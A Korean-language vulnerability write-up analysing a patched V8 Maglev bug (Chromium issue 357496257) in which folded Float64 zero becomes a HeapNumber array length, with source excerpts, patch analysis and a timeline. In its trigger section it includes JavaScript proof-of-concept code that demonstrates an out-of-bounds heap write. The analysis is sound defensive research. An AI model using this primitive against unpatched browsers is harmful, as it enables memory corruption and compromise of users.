---
layout: post
lang: ko
title: "Issue 357496257"
description: "Maglev가 Smi로 정확히 표현 가능한 결과를 Float64Constant로 fold하고 fast JSArray length에 box한 뒤, keyed store가 compressed HeapNumber pointer를 bound로 사용한 과정."
date: 2026-12-09 00:00:00 +0900
target: V8 Maglev
permalink: /ko/2026/12/09/chromium-issue-357496257.html
alternate_en: /2026/12/09/chromium-issue-357496257.html
alternate_ko: /ko/2026/12/09/chromium-issue-357496257.html
contents:
  - id: summary
    title: fold된 +0이 HeapNumber array length가 되는 과정
  - id: background
    title: Smi length와 backing capacity를 함께 쓰는 fast array
  - id: root-cause
    title: number canonicalization을 건너뛴 Float64 folding
  - id: impact
    title: store bound로 바뀐 compressed HeapNumber pointer
  - id: triggers
    title: underflow된 exponentiation이 손상된 array에 도달하는 과정
  - id: patch
    title: fold된 number constant canonicalization
  - id: timeline
    title: Timeline
sources:
  - title: Chromium 이슈 357496257
    url: https://issues.chromium.org/issues/357496257
  - title: 최초 JavaScript PoC
    url: https://issues.chromium.org/action/issues/357496257/attachments/58433810
  - title: regression 전 V8 revision
    url: https://chromium.googlesource.com/v8/v8/+/093e5480d6941534c6ad8d6f079bda9553cc2c05
  - title: Float64 constant-folding regression (CL 5756763)
    url: https://chromium-review.googlesource.com/c/v8/v8/+/5756763
  - title: fix 전 V8 revision
    url: https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6
  - title: Chromium 이슈 358437644 (duplicate)
    url: https://issues.chromium.org/issues/358437644
  - title: V8 main fix (CL 5782329)
    url: https://chromium-review.googlesource.com/c/v8/v8/+/5782329
  - title: 최초 영향 V8 tag 12.9.89
    url: https://chromium.googlesource.com/v8/v8/+/refs/tags/12.9.89
  - title: 최초 수정 V8 tag 12.9.158
    url: https://chromium.googlesource.com/v8/v8/+/refs/tags/12.9.158
  - title: V8 12.9.158 Chromium roll
    url: https://chromium.googlesource.com/chromium/src/+/017f7d62ac78a51933d5e5ebc3d69cf130b945ed
  - title: V8 source citation license (BSD 3-Clause)
    url: https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9/LICENSE
---

> [English]({{ '/2026/12/09/chromium-issue-357496257.html' | relative_url }}){: hreflang="en" lang="en"}

## Summary {#summary}

취약점은 Maglev의 Float64 산술 constant folding에서 발생한다. `CL 5756763`은 결과를 Smi로 정확히 표현할 수 있는데도 `Float64Constant`를 반환했다. `Array()`가 fold된 `+0`을 받을 때 Maglev는 elements allocation에는 Int32 0을 사용하면서 `JSArray::length`에는 원래 Float64 node를 남겼다. inlined allocation을 materialize하는 과정에서 이 field를 `HeapNumber(0.0)`으로 만들었다. 그 결과 backing store capacity는 0이지만 length field가 fast-array Smi invariant를 깨는 fast holey array가 생겼다. ([regression diff](https://chromium.googlesource.com/v8/v8/+/7e046b32e3f56a40e4600e588ae96ac02aa91b15^!/src/maglev/maglev-graph-builder.cc) / [fix 전 array construction:9968–10078](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#9968))

Release에서 fast-array consumer는 compressed HeapNumber pointer를 Smi length로 신뢰했다. keyed-store의 unsigned bounds check는 이 forged value를 기준으로 attacker가 선택한 index를 받아들였고, capacity가 0인 backing store 밖에 값을 썼다. 이 store는 `empty_fixed_array`를 base로 attacker-indexed, Smi-controlled 4-byte OOB write를 제공한다. 재현한 layout에서는 V8 pointer cage 안의 다른 tagged slot에 도달했다. 원본 보고서의 sparse store는 같은 malformed array를 `NormalizeElements()`로 처리하면서 `empty_fixed_array`를 넘어 읽었다. ([fix 전 keyed store:5465–5573](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#5465) / [원본 consumer:5533–5569](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/objects/js-objects.cc#5533))

`CL 5756763`은 2024년 8월 2일 잘못된 folding을 도입했다. 이 regression은 V8 12.9.89부터 12.9.157까지 존재한다. `CL 5782329`는 `GetNumberConstant()`를 추가했으며 V8 12.9.158에 처음 포함됐다. 이 helper는 Smi로 정확히 표현 가능한 결과가 tagged field에 도달하기 전에 Int32 constant로 되돌린다. ([regression commit](https://chromium.googlesource.com/v8/v8/+/7e046b32e3f56a40e4600e588ae96ac02aa91b15) / [fix commit](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9))

## Background {#background}

### fast array는 Smi length를 가진다

`JSArray::length`의 일반 Torque type은 `Number`지만, fast elements path는 non-negative Smi를 전제로 한다. elements field는 allocation capacity를 자체 Smi length로 기록하는 `FixedArray` 또는 `FixedDoubleArray`를 가리킨다. `LoadFastJSArrayLength()`는 이 invariant를 전제로 object field를 `TNode<Smi>`로 내보낸다. ([`JSArray` layout:61–66](https://chromium.googlesource.com/v8/v8/+/093e5480d6941534c6ad8d6f079bda9553cc2c05/src/objects/js-array.tq#61) / [`LoadFastJSArrayLength():2177–2186`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/codegen/code-stub-assembler.cc#2177))

```cpp
TNode<Smi> CodeStubAssembler::LoadFastJSArrayLength(TNode<JSArray> array) {
  TNode<Number> length = LoadJSArrayLength(array);
  CSA_DCHECK(this, Word32Or(IsFastElementsKind(LoadElementsKind(array)),
                            IsElementsKindInRange(
                                LoadElementsKind(array),
                                FIRST_ANY_NONEXTENSIBLE_ELEMENTS_KIND,
                                LAST_ANY_NONEXTENSIBLE_ELEMENTS_KIND)));
  // JSArray length is always a positive Smi for fast arrays.
  CSA_SLOW_DCHECK(this, TaggedIsPositiveSmi(length));
  return CAST(length);
}
```

### tagged Float64 value는 Smi-exact result를 canonicalize한다

regression 전 Maglev는 PoC의 숫자 연산에 `Float64Exponentiate`를 생성했다. 이후 tagged use는 Float64 node를 `GetTaggedValue()`에 넘겼다. 이때 `Float64ToTagged` conversion은 `kCanonicalizeSmi`를 사용하므로 `+0`은 Smi 0이 되고, `-0`, fraction, Smi range 밖의 값은 HeapNumber로 남았다. ([regression 전 Float64 operation:2250–2288](https://chromium.googlesource.com/v8/v8/+/093e5480d6941534c6ad8d6f079bda9553cc2c05/src/maglev/maglev-graph-builder.cc#2250) / [`GetTaggedValue():1437–1475`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#1437))

```cpp
case ValueRepresentation::kFloat64: {
  return alternative.set_tagged(AddNewNode<Float64ToTagged>(
      {value}, Float64ToTagged::ConversionMode::kCanonicalizeSmi));
}
```

### array inlining은 length를 두 representation으로 사용한다

length를 정적으로 알아내지 못한 one-argument `Array()` call에서 `TryReduceConstructArrayConstructor()`는 인자를 `AllocateElementsArray`와 `BuildAndAllocateJSArray` 양쪽에 넘긴다. `AllocateElementsArray`는 Int32 input을 선언하며 0일 때 `empty_fixed_array`를 선택한다. JSArray virtual object는 원래 node를 tagged length field로 유지한다. `CL 5756763` 전에는 runtime Float64 node가 첫 use에서 Int32 0으로, 두 번째 use에서 Smi 0으로 바뀌었다. ([regression 전 constructor path:9976–9988](https://chromium.googlesource.com/v8/v8/+/093e5480d6941534c6ad8d6f079bda9553cc2c05/src/maglev/maglev-graph-builder.cc#9976) / [`AllocateElementsArray` input과 zero path:1274–1294](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-ir.cc#1274))

```cpp
ValueNode* elements =
    AddNewNode<AllocateElementsArray>({args[0]}, allocation_type);
return BuildAndAllocateJSArray(initial_map, args[0], elements,
                               slack_tracking_prediction,
                               allocation_type);
```

## RCA {#root-cause}

### `CL 5756763`이 `Float64Constant(+0)`을 만든다

새 folding helper는 unary와 binary Float64 연산 결과에 `GetFloat64Constant()`를 사용했다. 원본 PoC에서 post-increment는 `v6`를 `-51979`에서 `-51978`로 바꾼다. `pow(-51978, -51978)`은 양수이며 `+0`으로 underflow한다. Maglev는 이 결과를 CL 이전의 non-constant exponentiation node 대신 Float64 constant로 기록한다. ([folding 구현:2256–2305](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#2256) / [최초 PoC](https://issues.chromium.org/action/issues/357496257/attachments/58433810))

```cpp
case Operation::kAdd:
  return GetFloat64Constant(cst_left.value() + cst_right);
case Operation::kSubtract:
  return GetFloat64Constant(cst_left.value() - cst_right);
case Operation::kMultiply:
  return GetFloat64Constant(cst_left.value() * cst_right);
case Operation::kDivide:
  return GetFloat64Constant(cst_left.value() / cst_right);
// ...
case Operation::kExponentiate:
  return GetFloat64Constant(
      base::ieee754::pow(cst_left.value(), cst_right));
```

### constructor는 Int32 conversion과 원래 constant를 따로 사용한다

`TryGetArrayContructorLength()`는 `SmiConstant`, `Int32Constant`, `Uint32Constant`만 인식한다. `Float64Constant(0.0)`은 known small length 0으로 분류되지 않는다. generic one-argument path는 comparison과 `AllocateElementsArray`에 constant의 Int32 conversion을 사용하지만, `BuildAndAllocateJSArray()`에는 원래 Float64 node를 넘긴다. ([constant whitelist:9968–9981](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#9968) / [generic constructor path:10055–10084](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#10055))

```cpp
switch (args[0]->opcode()) {
  case Opcode::kSmiConstant:
    return length->Cast<SmiConstant>()->value().value();
  case Opcode::kInt32Constant:
    return length->Cast<Int32Constant>()->value();
  case Opcode::kUint32Constant:
    return length->Cast<Uint32Constant>()->value();
  default:
    return {};
}

// ...
ValueNode* elements =
    AddNewNode<AllocateElementsArray>({args[0]}, allocation_type);
return BuildAndAllocateJSArray(initial_map, args[0], elements,
                               slack_tracking_prediction,
                               allocation_type);
```

### inlined allocation이 constant field를 HeapNumber로 materialize한다

`BuildInlinedAllocation()`은 일반 `GetTaggedValue()` path보다 먼저 `Float64Constant` field를 처리한다. virtual HeapNumber를 만든 뒤 field value로 materialize한다. 이 때문에 constant는 `Float64ToTagged(kCanonicalizeSmi)`를 거치지 않는다. 생성된 object는 fast holey map과 `empty_fixed_array` elements를 가지며, `JSArray::length`에는 `HeapNumber(0.0)` pointer가 들어간다. ([fix 전 materialization:11513–11546](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#11513))

```cpp
for (uint32_t i = 0; i < vobject->slot_count(); i++) {
  ValueNode* node = vobject->get_by_index(i);
  if (node->Is<VirtualObject>()) {
    // ...
  } else if (node->Is<Float64Constant>()) {
    node = BuildInlinedAllocationForHeapNumber(
        CreateHeapNumber(node->Cast<Float64Constant>()->value()),
        allocation_type);
  } else {
    node = GetTaggedValue(node);
  }
  values[i] = node;
}
```

## Impact analysis {#impact}

### Smi untagging이 compressed HeapNumber address를 decode한다

기본 4-GB pointer-compression 구성은 tagged value를 4 bytes로 저장한다. 31-bit Smi의 bit 0은 zero tag이며, `SmiToInt()`는 tagged word를 32-bit 값으로 truncate한 뒤 1 bit 오른쪽으로 shift한다. HeapObject pointer는 bit 0이 설정돼 있다. 같은 연산을 HeapObject의 compressed offset에 적용하면 address bit가 integer가 된다. 보고서에 기록된 length pointer `0x0005d179`는 `0x2e8bc`, 즉 190652가 된다. ([tagged storage:508–519](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/common/globals.h#508) / [32-bit Smi decode:78–91](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/include/v8-internal.h#78) / [보고된 HeapNumber](https://issues.chromium.org/issues/357496257))

### keyed store는 forged object length를 신뢰한다

Maglev의 non-growing fast-elements store는 기본 static type이 `Smi`인 `JSArray::length`를 load한다. 따라서 `GetInt32()`는 `UnsafeSmiUntag`을 선택하고, Release code는 type check 없이 tagged word를 shift한다. store는 요청된 index를 이 결과와 비교하고 elements object가 `fixed_array_map`을 가지는지 확인한 뒤 `StoreFixedArrayElementNoWriteBarrier`를 생성한다. 이 path는 backing `FixedArray::length`를 load하지 않는다. ([length load:4675–4690](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#4675) / [store bounds와 write:5487–5573](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#5487))

```cpp
if (is_jsarray) {
  length = GetInt32(BuildLoadJSArrayLength(object));
}
// ...
RETURN_IF_ABORT(TryBuildCheckInt32Condition(
    index, length, AssertCondition::kUnsignedLessThan,
    DeoptimizeReason::kOutOfBounds));

// Ensure that this is not a COW FixedArray.
RETURN_IF_ABORT(BuildCheckMaps(
    elements_array, base::VectorOf({broker()->fixed_array_map()})));

// ...
BuildStoreFixedArrayElement(elements_array, index, value);
```

x64의 마지막 node는 tagged elements pointer를 기준으로 `FixedArray::kHeaderSize - kHeapObjectTag + index * kTaggedSize` 위치에 값을 쓴다. elements가 `empty_fixed_array`면 index는 이 root 뒤의 4-byte-aligned word를 고른다. `HOLEY_SMI_ELEMENTS` specialization은 value를 signed 31-bit Smi로 제한하며, 실제로 쓰이는 값은 그 Smi의 tagged 32-bit representation이다. ([store용 Smi conversion:5453–5462](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/maglev-graph-builder.cc#5453) / [x64 element store:461–477](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/maglev/x64/maglev-assembler-x64-inl.h#461))

fix 전 Release build에서 관측한 한 layout에서는 `empty_fixed_array`와 length HeapNumber의 tagged offset이 각각 `0x775`, `0x4878d`였다. forged length는 `0x4878d >> 1 == 148422`였다. index 73733은 `0x48790`의 HeapNumber payload를 가리켰고 bounds check도 통과했다. JavaScript value `0x1337`은 tagged word `0x266e`를 저장했다. 이후 array length를 읽자 0 대신 `4.8606e-320`이 반환됐다. index는 allocation layout과 compressed address에 따라 달라진다. 이 primitive는 pointer-derived bound 안에서 elements base를 기준으로 한 tagged slot을 선택한다.

같은 root cause를 가진 duplicate 이슈 358437644에서도 이 invalid length가 generic keyed-store consumer에 도달한다. `EmitGenericElementStore()`도 `LoadFastJSArrayLength()`만 사용해 `if_in_bounds`로 분기한다. `StoreElementWithCapacity()`는 unchecked offset으로 먼저 hole을 load하고, prototype과 value check를 통과하면 같은 offset에 값을 쓴다. 두 동작 모두 capacity를 다시 검사하지 않는다. ([duplicate 이슈 358437644](https://issues.chromium.org/issues/358437644) / [generic length check:603–634](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/ic/keyed-store-generic.cc#603) / [generic store:425–528](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/ic/keyed-store-generic.cc#425))

### 원본 sparse store는 `empty_fixed_array`를 넘어 scan한다

최초 attachment의 Fuzzilli action은 sparse numeric index에 값을 쓴다. `JSObject::AddDataElement()`는 HeapNumber의 numeric value를 정상 array length 0으로 읽고, sparse index에 맞춰 dictionary elements를 선택한 뒤 normalization을 호출한다. 이어서 `HoleyElementsUsage()`는 같은 field에 `Smi::ToInt()`를 직접 적용하고 pointer-derived integer를 scan limit으로 사용한다. backing store capacity가 0인데도 각 iteration에서 `store->is_the_hole(i)`를 호출한다. ([`AddDataElement():5395–5447`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/objects/js-objects.cc#5395) / [`HoleyElementsUsage():5533–5569`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/objects/js-objects.cc#5533) / [`NormalizeImpl():2041–2070`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/objects/elements.cc#2041))

`FixedArray::get()`은 raw field load 전에 `DCHECK(IsInBounds(index))`만 실행한다. 따라서 Release normalization은 non-hole entry를 세는 동안 `empty_fixed_array` 뒤의 tagged word를 차례로 OOB read한다. ([`FixedArray::get():90–102`](https://chromium.googlesource.com/v8/v8/+/cf5523dcc3c7569868adc867c0196e9026bd42f6/src/objects/fixed-array-inl.h#90))

## Trigger mechanics {#triggers}

### underflow가 non-canonical zero를 만든다

최초 attachment는 post-increment 뒤의 값을 base와 exponent로 사용하므로 둘 다 `-51978`이다. exploration harness는 그 뒤 반환된 array를 mutate한다. V8 regression test는 harness를 없애고 zero-argument `push()`를 호출하며, 이 fast path가 손상된 length를 load한다. ([최초 attachment](https://issues.chromium.org/action/issues/357496257/attachments/58433810) / [수정 regression test](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9/test/mjsunit/maglev/regress-357496257.js))

```js
function bar(a) {
  a.push();
}

function foo() {
  const n = -51978;
  const a = Array(n ** n);
  bar(a);
}

%PrepareFunctionForOptimization(foo);
foo();
foo();
%OptimizeFunctionOnNextCall(foo);
foo();
```

### monomorphic Smi store가 forged bound를 사용한다

정상 holey Smi array로 학습한 store는 malformed object에도 같은 array map을 사용한다. 아래 index는 fix 전 Release build에서 관측한 layout에만 맞으며 length HeapNumber의 payload를 가리킨다. 첫 optimized `make()` call이 malformed array를 만들고, 별도로 optimize한 `store()`가 non-growing keyed-store path를 제공한다.

```js
function make() {
  const n = -51978;
  return Array(n ** n);
}
function store(array, index, value) {
  array[index] = value;
}

%PrepareFunctionForOptimization(make);
make();
make();
%OptimizeFunctionOnNextCall(make);
const bad = make();

const training = Array(100);
%PrepareFunctionForOptimization(store);
store(training, 0, 1);
store(training, 1, 1);
%OptimizeFunctionOnNextCall(store);
store(training, 2, 1);

// Layout-specific: HeapNumber::value_ in this run.
store(bad, 73733, 0x1337);
```

## Patch analysis {#patch}

`CL 5782329`는 `GetNumberConstant(double)`를 추가했다. `IsSmiDouble()`은 Smi range 안의 exact integer를 허용하되 `-0`은 제외한다. helper는 이런 값에는 `Int32Constant`를 반환하고 나머지는 `Float64Constant`로 유지한다. unary negate, increment, decrement와 binary add, subtract, multiply, divide, exponentiate의 folding 결과가 이 helper를 거친다. ([fix diff](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9^!/src/maglev/maglev-graph-builder.cc) / [`IsSmiDouble():189–199`](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9/src/numbers/conversions-inl.h#189))

```cpp
ValueNode* MaglevGraphBuilder::GetNumberConstant(double constant) {
  if (IsSmiDouble(constant)) {
    return GetInt32Constant(FastD2I(constant));
  }
  return GetFloat64Constant(constant);
}

// ...
case Operation::kExponentiate:
  return GetNumberConstant(
      base::ieee754::pow(cst_left.value(), cst_right));
```

PoC의 `+0`은 이제 `Int32Constant(0)`이 된다. `TryGetArrayContructorLength()`가 이 값을 인식하고, small constant-length branch는 `empty_fixed_array`와 함께 `GetSmiConstant(0)`을 `BuildAndAllocateJSArray()`에 넘긴다. `-0`, NaN, fractional result, Smi range 밖의 값은 Float64 constant로 남는다. ([수정된 producer:2256–2307](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9/src/maglev/maglev-graph-builder.cc#2256) / [small-array branch:10061–10065](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9/src/maglev/maglev-graph-builder.cc#10061))

## Timeline {#timeline}

| date | record |
| --- | --- |
| 2024-08-02 | [CL 5756763](https://chromium-review.googlesource.com/c/v8/v8/+/5756763)이 V8 revision [`7e046b32`](https://chromium.googlesource.com/v8/v8/+/7e046b32e3f56a40e4600e588ae96ac02aa91b15)에 land하며 number canonicalization이 없는 Float64 constant folding을 도입했다. |
| 2024-08-05 | [이슈 357496257](https://issues.chromium.org/issues/357496257)이 [Fuzzilli attachment](https://issues.chromium.org/action/issues/357496257/attachments/58433810)와 함께 보고됐다. |
| 2024-08-12 | [CL 5782329](https://chromium-review.googlesource.com/c/v8/v8/+/5782329)가 V8 revision [`d1c639cf`](https://chromium.googlesource.com/v8/v8/+/d1c639cf2b18256a1aea135d5cb210028c00d7a9)에 land하며 `GetNumberConstant()`를 추가했다. |
| 2024-08-13 | [ClusterFuzz가 fix를 검증했다](https://issues.chromium.org/issues/357496257#comment13). V8 revision 범위는 `#95577:#95578`이다. |
| 2024-11-19 | Chromium이 이슈의 [public-access restriction을 해제했다](https://issues.chromium.org/issues/357496257#comment17). |

영향을 받는 V8 tag는 12.9.89부터 12.9.157까지이며 12.9.158이 최초 수정 tag다. ([V8 12.9.89](https://chromium.googlesource.com/v8/v8/+/refs/tags/12.9.89) / [V8 12.9.157](https://chromium.googlesource.com/v8/v8/+/refs/tags/12.9.157) / [V8 12.9.158](https://chromium.googlesource.com/v8/v8/+/refs/tags/12.9.158))

Chrome은 M129 Dev build에서 이 구간을 배포했다. 최초 M129 Beta와 모든 M129 Stable build에는 fix가 포함됐다. ([최초 M129 Beta DEPS](https://chromium.googlesource.com/chromium/src/+/129.0.6668.12/DEPS) / [최초 M129 Stable DEPS](https://chromium.googlesource.com/chromium/src/+/129.0.6668.58/DEPS))

2026년 12월 9일 현재 Chromium public tracker에는 이 이슈의 CVE identifier가 기록돼 있지 않다. ([Chromium 이슈 357496257](https://issues.chromium.org/issues/357496257))
